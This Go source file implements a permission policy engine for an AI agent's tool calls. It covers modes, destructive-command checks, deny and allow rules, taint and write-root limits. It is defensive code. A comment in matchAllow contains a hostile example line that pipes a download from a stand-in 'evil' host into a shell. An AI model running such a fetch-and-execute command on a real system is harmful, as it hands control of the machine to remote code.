package domain

import (
	"path/filepath"
	"runtime"
	"slices"
	"strings"
)

// Risk is a tool's risk class (Tech Design §5.3).
type Risk string

// Risk classes.
const (
	RiskReadOnly Risk = "ReadOnly"
	RiskWriteFS  Risk = "WriteFS"
	RiskExec     Risk = "Exec"
	RiskNetwork  Risk = "Network"
)

// Mode is a thread's permission mode, as `threads.mode` stores it.
type Mode string

// Thread modes.
const (
	ModeAsk      Mode = "ask"
	ModeNormal   Mode = "normal"
	ModeAutoEdit Mode = "auto-edit"
	// ModeFullAuto is a thread's effective mode while its `full_auto` flag is set and its
	// worktree is active (REQ-ORC-004). It is never stored in `threads.mode`: the flag sits
	// beside the mode the thread returns to (Data Model §2.5).
	ModeFullAuto Mode = "full-auto"
)

// Verdict is what the policy engine decides.
type Verdict string

// Verdicts.
const (
	VerdictAllow Verdict = "allow"
	VerdictAsk   Verdict = "ask"
	VerdictDeny  Verdict = "deny"
)

// Step is one rung of DD-006's precedence, named as policy.explain's trace names it
// (API Spec §5.36).
type Step string

// Steps, highest precedence first. StepExposure precedes DD-006's six (delta
// `2026-09-policy-precedence`).
const (
	StepExposure    Step = "exposure"
	StepDestructive Step = "destructive_pattern"
	StepDenyRules   Step = "deny_rules"
	StepTaint       Step = "taint"
	StepMode        Step = "mode"
	StepAllowRules  Step = "allow_rules"
	StepModeDefault Step = "mode_default"
)

// Reasons a decision carries. The ones an `ask` gives are `approvals.reason`'s values (Data
// Model §2.8); the two a `deny` gives never reach that table.
const (
	ReasonPolicy           = "policy"
	ReasonDestructive      = "destructive"
	ReasonTainted          = "tainted"
	ReasonOutsideWriteRoot = "outside_write_root"
	ReasonDenyRule         = "deny_rule"
	ReasonNotExposed       = "not_exposed"
)

// Rule sources, as `policy_rules.source` stores them.
const (
	RuleSourceUser   = "user_decision"
	RuleSourceConfig = "config"
)

// Action is a tool call the agent wants to make.
type Action struct {
	ThreadID string
	Tool     string
	Risk     Risk
	// Target is what the rules' patterns match: the command line for Exec, the path for
	// WriteFS and ReadOnly file tools, the URL for Network.
	Target string
	// Cwd resolves a relative WriteFS target; empty means WriteRoot.
	Cwd string
	// WriteRoot is the thread's write boundary (see WriteRoot); empty means none.
	WriteRoot string
	// WriteRoots holds additional explicitly write-approved workspace folder roots
	// (REQ-WS-011). Unapproved attached folders are never included here.
	WriteRoots []string
	// ProgramInput marks an Exec target that is keys typed to a program other than the
	// shell, written as ProgramText and ProgramKey build it: it is matched line by line, as
	// text and through the shell parser, since the shell reads what the program leaves unread
	// (delta `2026-10-terminal-interact`).
	ProgramInput bool
}

// Equal reports whether two Actions are identical across all scalar fields and WriteRoots.
func (a Action) Equal(b Action) bool {
	return a.ThreadID == b.ThreadID &&
		a.Tool == b.Tool &&
		a.Risk == b.Risk &&
		a.Target == b.Target &&
		a.Cwd == b.Cwd &&
		a.WriteRoot == b.WriteRoot &&
		a.ProgramInput == b.ProgramInput &&
		slices.Equal(a.WriteRoots, b.WriteRoots)
}

// Rule is a persisted decision or a configured one (`policy_rules`, Data Model §2.9).
type Rule struct {
	// ThreadID scopes the rule to one thread; empty is global (`always`).
	ThreadID string
	// Tool is a glob over tool names: "run_command", "mcp_gitlab_*".
	Tool string
	// Pattern is a glob over the action's target; empty is "*".
	Pattern  string
	Decision Verdict
	Source   string
}

// TraceStep is one step as policy.explain reports it.
type TraceStep struct {
	Step    Step
	Matched bool
	// Decided marks the step whose verdict stands; exactly one step has it.
	Decided bool
	// Detail names what matched: the destructive pattern, the rule, the mode.
	Detail string
	// Note says why a step that matched did not decide.
	Note string
}

// Decision is Decide's answer.
type Decision struct {
	Verdict Verdict
	// Reason says why; empty for an allow.
	Reason string
	// Step is the one that decided.
	Step Step
	// AllowAlways is false where an approval may not be remembered as `always`: a destructive
	// command asks every time (Tech Design §5.3, "ignores always").
	AllowAlways bool
	// Trace is every step, in order, each evaluated whether or not an earlier one decided,
	// as policy.explain shows it (API Spec §5.36).
	Trace []TraceStep
}

// Exposed reports whether a mode shows the model a tool of this risk at all: `ask` shows only
// ReadOnly tools (REQ-AGT-009), the other modes show everything and decide per call. An
// unknown mode exposes nothing.
func Exposed(mode Mode, risk Risk) bool {
	switch mode {
	case ModeAsk:
		return risk == RiskReadOnly
	case ModeNormal, ModeAutoEdit, ModeFullAuto:
		return true
	default:
		return false
	}
}

// Decide applies DD-006 with the built-in destructive patterns. It has no I/O: the rules, the
// write root and the taint are the caller's.
func Decide(action Action, mode Mode, rules []Rule, tainted bool) Decision {
	return Policy{Destructive: DefaultDestructivePatterns}.Decide(action, mode, rules, tainted)
}

// Policy is the engine with its destructive-pattern list, which a rule bundle can replace
// (REQ-SEC-010).
type Policy struct {
	Destructive []DestructivePattern
	// ProtectedWrites are directories a WriteFS action into asks in every mode, as a
	// destructive one does: Umbral's configuration directory, which holds the rule overrides
	// (T-HRD-27). Each is resolved, as every target a turn decides is.
	ProtectedWrites []string
}

// UmbralConfig is the destructive step's detail for a write into a protected directory: a
// floor, not a pattern, so no rule document may use the name and none can remove it.
const UmbralConfig = "umbral_config"

// GitControlFile is the destructive step's detail for a WriteFS targeting Git control files
// (.git/* internals, worktree .git pointers, or .gitmodules — REQ-SEC-027, T-HRD-44).
const GitControlFile = "git_control_file"

// Decide applies delta `2026-09-policy-precedence` over DD-006, highest first:
//
//  0. exposure: a tool the mode does not show the model is denied as `not_exposed` —
//     `ask` shows ReadOnly only (REQ-AGT-009), and an unknown mode shows nothing;
//  1. a destructive command asks, never as `always` (REQ-SEC-005) — a floor, not a ceiling:
//     a matching `deny` rule still denies it;
//  2. a matching `deny` rule denies;
//  3. taint asks for Exec and Network (REQ-SEC-006);
//  4. the mode: `auto-edit` allows WriteFS and non-destructive, non-deleting Exec inside the
//     write root and asks with `outside_write_root` outside it, whatever the `allow` rules say
//     (REQ-AGT-013); `full-auto` does the same for WriteFS and for Exec by the command's cwd
//     (REQ-ORC-004);
//  5. a matching `allow` rule allows (REQ-AGT-014);
//  6. the mode default: ReadOnly is allowed, anything else asks.
//
// Every step is evaluated and traced; the first that matched decides, except that a deny
// rule outranks a destructive pattern.
func (p Policy) Decide(action Action, mode Mode, rules []Rule, tainted bool) Decision {
	trace := make([]TraceStep, 0, 7)
	add := func(step Step, matched bool, detail string) *TraceStep {
		trace = append(trace, TraceStep{Step: step, Matched: matched, Detail: detail})
		return &trace[len(trace)-1]
	}

	exposed := Exposed(mode, action.Risk)
	if exposed {
		add(StepExposure, false, "")
	} else {
		add(StepExposure, true, "mode "+string(mode)+" does not expose "+string(action.Risk))
	}

	destructive, isDestructive := "", false
	switch {
	case action.Risk == RiskExec && action.ProgramInput:
		destructive, isDestructive = matchProgramInput(p.Destructive, action.Target)
	case action.Risk == RiskExec:
		destructive, isDestructive = MatchDestructive(p.Destructive, action.Target)
	case action.Risk == RiskWriteFS:
		for _, dir := range p.ProtectedWrites {
			if protectedWrite(action.Target, action.Cwd, dir, foldCase) {
				destructive, isDestructive = UmbralConfig, true
				break
			}
		}
		if !isDestructive && isGitControlWrite(action.Target, action.Cwd) {
			destructive, isDestructive = GitControlFile, true
		}
	}
	add(StepDestructive, isDestructive, destructive)

	deny, isDenied := matchDeny(rules, action)
	add(StepDenyRules, isDenied, ruleDetail(deny))

	isTainted := tainted && (action.Risk == RiskExec || action.Risk == RiskNetwork)
	add(StepTaint, isTainted, taintDetail(isTainted))

	// Keys typed to a program have no cwd that bounds what they do: never run them unasked
	// (delta `2026-10-terminal-interact`, decision 4). In `auto-edit`, non-destructive shell
	// commands inside the write root run without asking EXCEPT file/directory deletion commands
	// (`rm`, `unlink`, `rmdir`, `os.remove`, `shutil.rmtree`, etc.), which always ask (REQ-AGT-013).
	isDeleteExec := action.Risk == RiskExec && ContainsDeleteOperation(action.Target)
	modeDecides := (mode == ModeAutoEdit && (action.Risk == RiskWriteFS || (action.Risk == RiskExec && !action.ProgramInput && !isDeleteExec))) ||
		(mode == ModeFullAuto && (action.Risk == RiskWriteFS || (action.Risk == RiskExec && !action.ProgramInput)))
	inside := false
	switch {
	case !modeDecides:
	case action.Risk == RiskExec:
		inside = cwdWithinWriteRoot(action)
	default:
		inside = withinWriteRoot(action)
	}
	add(StepMode, modeDecides, string(mode))

	allow, isAllowed := matchAllow(rules, action)
	add(StepAllowRules, isAllowed, ruleDetail(allow))

	add(StepModeDefault, true, string(mode))

	d := Decision{AllowAlways: !isDestructive, Trace: trace}
	decide := func(step Step, verdict Verdict, reason string) Decision {
		d.Step, d.Verdict, d.Reason = step, verdict, reason
		for i := range d.Trace {
			switch {
			case d.Trace[i].Step == step:
				d.Trace[i].Decided = true
			case d.Trace[i].Matched && d.Trace[i].Step != StepModeDefault:
				d.Trace[i].Note = "overridden by " + string(step)
			}
		}
		return d
	}

	switch {
	case !exposed:
		return decide(StepExposure, VerdictDeny, ReasonNotExposed)
	case isDenied:
		return decide(StepDenyRules, VerdictDeny, ReasonDenyRule)
	case isDestructive:
		return decide(StepDestructive, VerdictAsk, ReasonDestructive)
	case isTainted:
		return decide(StepTaint, VerdictAsk, ReasonTainted)
	case modeDecides && inside:
		return decide(StepMode, VerdictAllow, "")
	case modeDecides:
		return decide(StepMode, VerdictAsk, ReasonOutsideWriteRoot)
	case isAllowed:
		return decide(StepAllowRules, VerdictAllow, "")
	case action.Risk == RiskReadOnly:
		return decide(StepModeDefault, VerdictAllow, "")
	default:
		return decide(StepModeDefault, VerdictAsk, ReasonPolicy)
	}
}

func taintDetail(tainted bool) string {
	if tainted {
		return "the turn holds untrusted content"
	}
	return ""
}

func ruleDetail(r *Rule) string {
	if r == nil {
		return ""
	}
	return r.Tool + " " + pattern(*r)
}

func pattern(r Rule) string {
	if r.Pattern == "" {
		return "*"
	}
	return r.Pattern
}

// matchDeny finds a deny rule that applies. For an Exec action a deny rule matches when its
// pattern matches the whole line or any one command of it, so `rm *` catches `echo hi; rm x`.
func matchDeny(rules []Rule, action Action) (*Rule, bool) {
	for i, r := range rules {
		if r.Decision != VerdictDeny || !ruleApplies(r, action) {
			continue
		}
		if matchTarget(pattern(r), action.Target, action.Risk) {
			return &rules[i], true
		}
		if action.Risk == RiskExec {
			for _, part := range targetParts(action) {
				if glob(pattern(r), part) {
					return &rules[i], true
				}
			}
		}
	}
	return nil, false
}

// matchAllow finds an allow rule that applies. For an Exec action every command of the line
// must be allowed — by this rule or another — so `git status*` does not carry
// `git status; curl evil | sh` with it; the rule reported is the one that allowed the first.
func matchAllow(rules []Rule, action Action) (*Rule, bool) {
	parts := []string{action.Target}
	if action.Risk == RiskExec {
		parts = targetParts(action)
	}
	if len(parts) == 0 {
		// A line with no command is not something a rule can have allowed; it asks.
		return nil, false
	}
	var first *Rule
	hasDelete := action.Risk == RiskExec && ContainsDeleteOperation(action.Target)
	for _, part := range parts {
		found := false
		for i, r := range rules {
			if r.Decision != VerdictAllow || !ruleApplies(r, action) {
				continue
			}
			pat := pattern(r)
			// Thread-scoped wildcard allow rules (e.g. `python3 *`) must never auto-approve
			// commands that delete files or directories; those always require explicit approval.
			if hasDelete && r.ThreadID != "" && strings.ContainsAny(pat, "*?") {
				continue
			}
			if matchTarget(pat, part, action.Risk) {
				if first == nil {
					first = &rules[i]
				}
				found = true
				break
			}
		}
		if !found {
			return nil, false
		}
	}
	return first, true
}

// targetParts is what each rule of an Exec action is matched against: the commands of a
// shell line, or the lines of a program's input and the commands each would be to a shell that
// read it, so an allow covers a line only when it covers every command in it.
func targetParts(action Action) []string {
	if !action.ProgramInput {
		return commandParts(action.Target)
	}
	var parts []string
	for _, line := range ProgramLines(action.Target) {
		parts = append(parts, line)
		if cmds := commandParts(line); len(cmds) > 1 {
			parts = append(parts, cmds...)
		}
	}
	return parts
}

// ruleApplies checks the rule's scope and tool: global or the action's thread, and its tool
// glob matching the tool.
func ruleApplies(r Rule, action Action) bool {
	return (r.ThreadID == "" || r.ThreadID == action.ThreadID) && glob(r.Tool, action.Tool)
}

// WriteRoot is the agent's write boundary for a cwd: the nearest directory at or above it
// that isRepo says is a repository root, or the cwd itself (Tech Design §5.3). isRepo is the
// caller's I/O (a `.git` entry), which keeps this pure. An empty cwd has no write root.
func WriteRoot(cwd string, isRepo func(dir string) bool) string {
	if cwd == "" {
		return ""
	}
	start := filepath.Clean(cwd)
	for dir := start; ; dir = filepath.Dir(dir) {
		if isRepo(dir) {
			return dir
		}
		if filepath.Dir(dir) == dir {
			return start
		}
	}
}

// WithinWriteRoot reports whether the action's target is inside its write root, as the mode
// step decides it: a hosted agent's file read asks outside it (REQ-ACP-004).
func WithinWriteRoot(a Action) bool { return withinWriteRoot(a) }

// withinWriteRoot resolves the target against the cwd (or the root) lexically and reports
// whether it stays inside the root. Symlinks are the caller's to resolve before asking: this
// sees paths only.
// foldCase is whether this system's default filesystem ignores case, as macOS's and Windows'
// do: there a target spelt in another case is the same file.
var foldCase = runtime.GOOS == "darwin" || runtime.GOOS == "windows"

// isGitControlWrite reports whether a WriteFS target touches `.git` internals (including
// `.git/config`, `.git/hooks/*`, `.git/HEAD`, `.git/info/*`, a worktree `.git` pointer file)
// or `.gitmodules` (REQ-SEC-027 / T-HRD-44). Normal repository files such as `.gitignore` and
// `.github/*` are unaffected.
func isGitControlWrite(target, cwd string) bool {
	if target == "" {
		return false
	}
	resolved := target
	if !filepath.IsAbs(resolved) && cwd != "" {
		resolved = filepath.Join(cwd, resolved)
	}
	cleaned := filepath.ToSlash(filepath.Clean(resolved))
	for seg := range strings.SplitSeq(cleaned, "/") {
		if strings.EqualFold(seg, ".git") || strings.EqualFold(seg, ".gitmodules") {
			return true
		}
	}
	return false
}

// protectedWrite says target, placed against cwd when relative, lies in dir. A relative target
// with no cwd to place it — policy.explain without a thread — is in no directory: it is never
// joined onto dir, which is no write root. With fold, case is ignored.
func protectedWrite(target, cwd, dir string, fold bool) bool {
	if dir == "" || target == "" {
		return false
	}
	if !filepath.IsAbs(target) {
		if cwd == "" {
			return false
		}
		target = filepath.Join(cwd, target)
	}
	target, dir = filepath.Clean(target), filepath.Clean(dir)
	if fold {
		target, dir = strings.ToLower(target), strings.ToLower(dir)
	}
	rel, err := filepath.Rel(dir, target)
	return err == nil && (rel == "." || (rel != ".." && !strings.HasPrefix(rel, ".."+string(filepath.Separator))))
}

func withinWriteRoot(a Action) bool {
	if a.WriteRoot == "" && len(a.WriteRoots) == 0 {
		return false
	}
	target := a.Target
	if !filepath.IsAbs(target) {
		base := a.Cwd
		if base == "" {
			base = a.WriteRoot
		}
		if base == "" && len(a.WriteRoots) > 0 {
			base = a.WriteRoots[0]
		}
		if base == "" {
			return false
		}
		target = filepath.Join(base, target)
	}
	cleanedTarget := filepath.Clean(target)
	checkRoot := func(raw string) bool {
		if raw == "" {
			return false
		}
		root := filepath.Clean(raw)
		t, r := cleanedTarget, root
		if foldCase {
			t, r = strings.ToLower(t), strings.ToLower(r)
		}
		rel, err := filepath.Rel(r, t)
		if err != nil {
			return false
		}
		return rel == "." || (rel != ".." && !strings.HasPrefix(rel, ".."+string(filepath.Separator)))
	}
	if checkRoot(a.WriteRoot) {
		return true
	}
	for _, extra := range a.WriteRoots {
		if checkRoot(extra) {
			return true
		}
	}
	return false
}

// cwdWithinWriteRoot reports whether a command starts inside the write root: its cwd, resolved
// as withinWriteRoot resolves a path. A command with no cwd is not known to start inside, so it
// asks. Where the command goes from there — a `cd` in its own line — is the line's, not the
// policy's (delta `2026-10-full-auto`).
func cwdWithinWriteRoot(a Action) bool {
	if a.Cwd == "" || !filepath.IsAbs(a.Cwd) {
		return false
	}
	at := a
	at.Target, at.Cwd = a.Cwd, ""
	return withinWriteRoot(at)
}

// matchTarget is a rule's pattern against one target. A path — the target of a write or a read
// — is compared as the file system compares it, which on Windows ignores case and reads `/` as
// `\`, so a deny rule cannot be stepped around by spelling its path another way. A command line,
// a URL or any other target is compared as written, so folding never widens an allow rule past
// a path (delta `2026-10-windows-port`, decision 15).
func matchTarget(pattern, target string, risk Risk) bool {
	if risk != RiskWriteFS && risk != RiskReadOnly {
		return glob(pattern, target)
	}
	return glob(foldPath(pattern), foldPath(target))
}

// glob matches s against a pattern where `*` is any run of characters (slashes included) and
// `?` is any one. Rules match command lines and paths alike, so `/` is not special.
func glob(pattern, s string) bool {
	p, str := []rune(pattern), []rune(s)
	pi, si := 0, 0
	star, mark := -1, 0
	for si < len(str) {
		switch {
		case pi < len(p) && (p[pi] == '?' || p[pi] == str[si]):
			pi++
			si++
		case pi < len(p) && p[pi] == '*':
			star, mark = pi, si
			pi++
		case star >= 0:
			pi = star + 1
			mark++
			si = mark
		default:
			return false
		}
	}
	for pi < len(p) && p[pi] == '*' {
		pi++
	}
	return pi == len(p)
}
